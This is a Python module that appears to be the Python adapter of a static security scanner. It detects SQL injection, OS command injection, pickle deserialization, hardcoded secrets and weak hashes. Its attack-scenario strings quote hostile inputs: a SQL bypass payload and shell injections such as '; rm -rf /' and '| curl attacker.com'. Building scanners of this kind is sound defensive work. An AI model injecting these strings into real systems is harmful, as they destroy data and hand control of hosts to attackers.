"""
CYVERION 2.0 — Python Security Adapter
Handles Python AST inspection, structural pattern detection, and compile validation.
"""
from __future__ import annotations

import ast
import re
from typing import List, Optional, Tuple

from .base import BaseLanguageAdapter, LanguageFinding


class PythonAdapter(BaseLanguageAdapter):

    def __init__(self):
        super().__init__("Python", {".py"})

    def validate_syntax(self, content: str) -> Tuple[bool, Optional[str]]:
        try:
            ast.parse(content)
            return True, None
        except SyntaxError as e:
            return False, f"Python SyntaxError on line {e.lineno}: {e.msg}"
        except Exception as e:
            return False, str(e)

    def scan_file(
        self,
        rel_path: str,
        content: str,
        category_filter: Optional[str] = None
    ) -> List[LanguageFinding]:
        findings: List[LanguageFinding] = []
        lines = content.splitlines(keepends=True)

        # 1. AST-based analysis
        try:
            tree = ast.parse(content)
            for node in ast.walk(tree):
                # SQL Injection: cursor.execute / connection.execute with formatting or binary op
                if isinstance(node, ast.Call):
                    func_name = ""
                    if isinstance(node.func, ast.Attribute):
                        func_name = node.func.attr
                    elif isinstance(node.func, ast.Name):
                        func_name = node.func.id

                    if func_name in ("execute", "raw", "executemany") and node.args:
                        first_arg = node.args[0]
                        # check if first arg is an f-string, %-format, or addition
                        is_dynamic_sql = False
                        if isinstance(first_arg, ast.JoinedStr):
                            is_dynamic_sql = True
                        elif isinstance(first_arg, ast.BinOp) and isinstance(first_arg.op, (ast.Add, ast.Mod)):
                            is_dynamic_sql = True
                        elif isinstance(first_arg, ast.Call) and isinstance(first_arg.func, ast.Attribute) and first_arg.func.attr == "format":
                            is_dynamic_sql = True

                        if is_dynamic_sql:
                            start_line, end_line, snippet = self.extract_surrounding_context(lines, node.lineno, window=2)
                            findings.append(
                                LanguageFinding(
                                    finding_id=f"PY-SQLI-{node.lineno}",
                                    title="SQL Injection via Dynamic Query Construction",
                                    cwe="CWE-89",
                                    severity="CRITICAL",
                                    confidence=0.96,
                                    file_path=rel_path,
                                    line_start=node.lineno,
                                    line_end=node.end_lineno or node.lineno,
                                    vulnerable_code=snippet.strip() or lines[node.lineno - 1].strip(),
                                    technical_explanation="The database execution call dynamically concatenates or formats parameters directly into the query string instead of using parameterized placeholders.",
                                    root_cause="Untrusted query formatting allows SQL structure alteration by malicious input.",
                                    attack_scenario="An attacker supplies a quote payload (' OR 1=1 --) to bypass authentication or extract sensitive records.",
                                    security_impact="Unauthorized data extraction, complete database read/write access, and credential harvesting.",
                                    evidence={"ast_node": "Call.execute", "arg_type": type(first_arg).__name__, "line": node.lineno},
                                    recommended_remediation="Refactor to parameterized query execution using positional bind parameters: cursor.execute('SELECT * FROM tbl WHERE id = %s', (val,))",
                                    verification_procedure="1. Verify query compiles with bind variables. 2. Pass quote payload and confirm database driver escapes characters properly.",
                                    status="New",
                                    suggested_fix="cursor.execute('SELECT * FROM users WHERE id = %s', (user_id,))",
                                    language="Python",
                                    category="sqli",
                                    cvss_score=9.8,
                                )
                            )

                    # Command Injection: os.system, subprocess.Popen/run with shell=True
                    if func_name in ("system", "popen"):
                        if isinstance(node.func, ast.Attribute) and getattr(node.func.value, "id", "") == "os":
                            start_line, end_line, snippet = self.extract_surrounding_context(lines, node.lineno, window=2)
                            findings.append(
                                LanguageFinding(
                                    finding_id=f"PY-CMDI-{node.lineno}",
                                    title="OS Command Injection via os.system",
                                    cwe="CWE-78",
                                    severity="CRITICAL",
                                    confidence=0.98,
                                    file_path=rel_path,
                                    line_start=node.lineno,
                                    line_end=node.end_lineno or node.lineno,
                                    vulnerable_code=lines[node.lineno - 1].strip(),
                                    technical_explanation="Direct execution of system commands via os.system initiates a subshell that interprets shell metacharacters.",
                                    root_cause="Invoking system shell without argument tokenization or validation.",
                                    attack_scenario="An attacker appends shell operators (; rm -rf / or | curl attacker.com) to execute arbitrary commands.",
                                    security_impact="Host compromise, remote code execution, and lateral infrastructure movement.",
                                    evidence={"call": "os.system", "line": node.lineno},
                                    recommended_remediation="Replace os.system with subprocess.run using a list of arguments and shell=False.",
                                    verification_procedure="Assert that subprocess.run is executed with shell=False and command arguments are passed as a list.",
                                    status="New",
                                    suggested_fix="subprocess.run(['command', arg], shell=False, check=True)",
                                    language="Python",
                                    category="cmdi",
                                    cvss_score=9.8,
                                )
                            )

                    # Deserialization: pickle.loads, yaml.load without SafeLoader
                    if func_name in ("loads", "load"):
                        mod_name = getattr(node.func.value, "id", "") if isinstance(node.func, ast.Attribute) else ""
                        if mod_name == "pickle":
                            findings.append(
                                LanguageFinding(
                                    finding_id=f"PY-DESER-{node.lineno}",
                                    title="Insecure Deserialization via pickle",
                                    cwe="CWE-502",
                                    severity="CRITICAL",
                                    confidence=0.97,
                                    file_path=rel_path,
                                    line_start=node.lineno,
                                    line_end=node.end_lineno or node.lineno,
                                    vulnerable_code=lines[node.lineno - 1].strip(),
                                    technical_explanation="Python pickle deserialization can instantiate arbitrary objects and execute __reduce__ methods upon unpickling.",
                                    root_cause="Deserializing untrusted byte streams using the unsafe pickle protocol.",
                                    attack_scenario="An attacker supplies a crafted serialized payload containing arbitrary OS commands.",
                                    security_impact="Arbitrary remote code execution in the context of the running Python process.",
                                    evidence={"call": "pickle.loads", "line": node.lineno},
                                    recommended_remediation="Use secure data serialization formats such as JSON (json.loads) or Protocol Buffers.",
                                    verification_procedure="Verify that pickle.loads is replaced with json.loads and untrusted data cannot invoke constructor logic.",
                                    status="New",
                                    suggested_fix="data = json.loads(payload)",
                                    language="Python",
                                    category="deserialization",
                                    cvss_score=9.8,
                                )
                            )
        except Exception:
            pass  # Fall back to regex patterns

        # 2. Structural Patterns
        patterns = [
            (
                r'(?i)(api[_-]?key|secret|password|auth[_-]?token)\s*=\s*[\'"][A-Za-z0-9_\-\.]{12,}[\'"]',
                "Hardcoded Secret / API Token in Source Code",
                "CWE-798",
                "HIGH",
                0.94,
                "Sensitive authentication secret or API credential committed directly into source code.",
                "Credentials checked into code repository are exposed to anyone with code access.",
                "Extract leaked key and access protected cloud resources or APIs.",
                "account takeover or unauthorized service consumption.",
                "Load credentials from environment variables (os.environ.get) or a secure secrets vault.",
                "Confirm literal string is removed and os.environ.get is used.",
                'API_KEY = os.environ.get("API_KEY", "")',
                "secrets",
                7.5,
            ),
            (
                r'subprocess\.(run|Popen|call)\s*\([^)]*shell\s*=\s*True',
                "Command Injection via subprocess with shell=True",
                "CWE-78",
                "CRITICAL",
                0.97,
                "subprocess invoked with shell=True processes command strings through the system shell.",
                "Enabling shell=True permits command chaining via metacharacters.",
                "Inject metacharacters (; & | `) into arguments to execute arbitrary shell commands.",
                "Remote system compromise.",
                "Set shell=False and pass arguments as a list of strings.",
                "Verify shell=False in call signature.",
                "subprocess.run(['cmd', arg], shell=False, check=True)",
                "cmdi",
                9.8,
            ),
            (
                r'(?i)(md5|sha1)\s*\(',
                "Weak Cryptographic Hash Function (MD5/SHA1)",
                "CWE-327",
                "MEDIUM",
                0.90,
                "MD5 and SHA-1 are cryptographically broken algorithms susceptible to collision attacks.",
                "Use of obsolete hashing algorithms.",
                "Generate collision payload or reverse cracked hashes.",
                "Integrity validation bypass or credential exposure.",
                "Upgrade to SHA-256 (hashlib.sha256) or bcrypt/argon2 for password hashing.",
                "Verify hashlib.sha256() is utilized.",
                "hashlib.sha256(data.encode('utf-8')).hexdigest()",
                "crypto",
                5.9,
            ),
        ]

        for pattern, title, cwe, sev, conf, expl, rc, att, imp, rec, ver, fix, cat, cvss in patterns:
            for idx, line in enumerate(lines, start=1):
                if "[CYVERION-REMEDIATED]" in line:
                    continue
                if re.search(pattern, line):
                    findings.append(
                        LanguageFinding(
                            finding_id=f"PY-{cat.upper()}-{idx}",
                            title=title,
                            cwe=cwe,
                            severity=sev,
                            confidence=conf,
                            file_path=rel_path,
                            line_start=idx,
                            line_end=idx,
                            vulnerable_code=line.strip(),
                            technical_explanation=expl,
                            root_cause=rc,
                            attack_scenario=att,
                            security_impact=imp,
                            evidence={"line": idx, "match": line.strip()},
                            recommended_remediation=rec,
                            verification_procedure=ver,
                            status="New",
                            suggested_fix=fix,
                            language="Python",
                            category=cat,
                            cvss_score=cvss,
                        )
                    )

        if category_filter:
            findings = [f for f in findings if f.category.lower() == category_filter.lower()]
        return findings
